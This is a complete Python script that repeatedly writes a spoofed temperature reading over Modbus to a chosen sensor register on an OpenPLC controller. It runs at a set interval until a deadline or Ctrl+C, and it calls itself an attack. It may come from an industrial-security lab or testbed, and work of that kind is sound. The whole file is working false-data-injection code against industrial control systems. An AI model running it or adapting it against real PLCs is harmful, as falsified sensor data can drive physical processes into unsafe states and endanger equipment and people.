"""Continuously overwrite one OpenPLC temperature-sensor register."""

import argparse
import time

import config
from plc_module import PLCModule


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--sensor",
        type=int,
        default=config.COMPROMISED_SENSOR_ID,
        choices=(1, 2, 3),
        help="temperature sensor register to overwrite (1-3)",
    )
    parser.add_argument(
        "--temp",
        type=float,
        default=config.FALSE_TEMPERATURE,
        help="false temperature in C to inject",
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=0.2,
        help="seconds between Modbus write requests",
    )
    parser.add_argument(
        "--duration",
        type=float,
        default=None,
        help="optional max attack duration in seconds",
    )
    args = parser.parse_args()
    if args.interval <= 0:
        parser.error("interval must be positive")

    plc = PLCModule()
    temperature_x10 = round(args.temp * 10)
    deadline = None if args.duration is None else time.monotonic() + args.duration

    try:
        plc.connect()
        print(
            f"Writing {args.temp:.1f} C to sensor {args.sensor} every "
            f"{args.interval:.2f}s on {config.PLC_IP}:{config.PLC_PORT}. "
            "Press Ctrl+C to stop.",
            flush=True,
        )
        while deadline is None or time.monotonic() < deadline:
            plc.write_sensor_temperature(args.sensor, temperature_x10)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\nAttack stopped.")
    finally:
        plc.close()


if __name__ == "__main__":
    main()
